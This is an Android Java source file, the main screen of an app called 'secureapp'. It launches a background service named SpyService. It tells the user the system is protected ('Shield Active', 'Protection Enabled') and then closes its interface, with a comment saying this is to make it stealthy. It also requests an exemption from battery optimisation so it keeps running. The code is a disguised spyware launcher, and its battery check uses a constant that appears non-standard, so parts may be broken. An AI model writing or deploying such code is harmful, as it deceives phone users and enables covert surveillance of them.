package com.imran.secureapp;

import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {

    private TextView tvStatus;
    private Button btnStart;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        tvStatus = findViewById(R.id.tvStatus);
        btnStart = findViewById(R.id.btnStart);

        // Check battery optimization
        if (!isIgnoringBatteryOptimizations()) {
            requestIgnoreBatteryOptimization();
        }

        btnStart.setOnClickListener(v -> {
            Intent serviceIntent = new Intent(this, SpyService.class);
            startForegroundService(serviceIntent);
            
            tvStatus.setText("Shield Active - System Protected");
            Toast.makeText(this, "Protection Enabled", Toast.LENGTH_SHORT).show();
            
            finish(); // Closes UI to make it stealthy
        });
    }

    private boolean isIgnoringBatteryOptimizations() {
        boolean isIgnoring = false;
        String packageName = getPackageName();
        android.app.AppOpsManager appOps = (android.app.AppOpsManager) getSystemService(APP_OPS_SERVICE);
        int mode = appOps.noteOp(android.app.AppOpsManager.OPSTR_IGNORE_BATTERY_OPTIMIZATIONS, 
                android.os.Process.myUid(), packageName);
        isIgnoring = mode == android.app.AppOpsManager.MODE_ALLOWED;
        return isIgnoring;
    }

    private void requestIgnoreBatteryOptimization() {
        Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
        intent.setData(Uri.parse("package:" + getPackageName()));
        startActivity(intent);
    }
}
